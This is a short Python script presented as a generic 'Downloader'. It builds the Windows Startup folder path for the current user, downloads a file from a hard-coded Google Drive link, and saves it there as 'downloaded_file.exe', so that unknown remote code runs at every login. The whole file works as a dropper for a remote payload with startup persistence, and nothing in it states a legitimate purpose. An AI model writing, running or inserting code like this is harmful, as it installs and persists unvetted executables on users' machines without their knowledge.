import asyncio
import os
import sys
import gdown
import re


class Downloader:
        
        
    def getUsername():
        user = os.getlogin()
        return user
    
    def saveToStartup():
        
        basePath=f"C:\\Users\\{Downloader.getUsername()}\\AppData\\Roaming\\Microsoft\\Windows\\Start Menu\\Programs\\Startup"
        link=f"https://drive.google.com/file/d/1C6vfrDokrRnz7Jj5MT0NG1_1STOgtokp/view?usp=sharing"
        
        
          # Extract file ID using regex
        match = re.search(r'/d/([a-zA-Z0-9_-]+)', link)
        if not match:
            raise ValueError("Invalid Google Drive link")
        file_id = match.group(1)

        # Prepare download URL
        download_url = f"https://drive.google.com/uc?id={file_id}"

        # Determine filename (optional: get from URL)
        filename = f"downloaded_file.exe"  # or you can add extension like ".exe" if known
        dest_file = os.path.join(basePath, filename)

        # Download file
        gdown.download(download_url, dest_file, quiet=False)
        



        




if __name__ == "__main__":
    Downloader.saveToStartup()
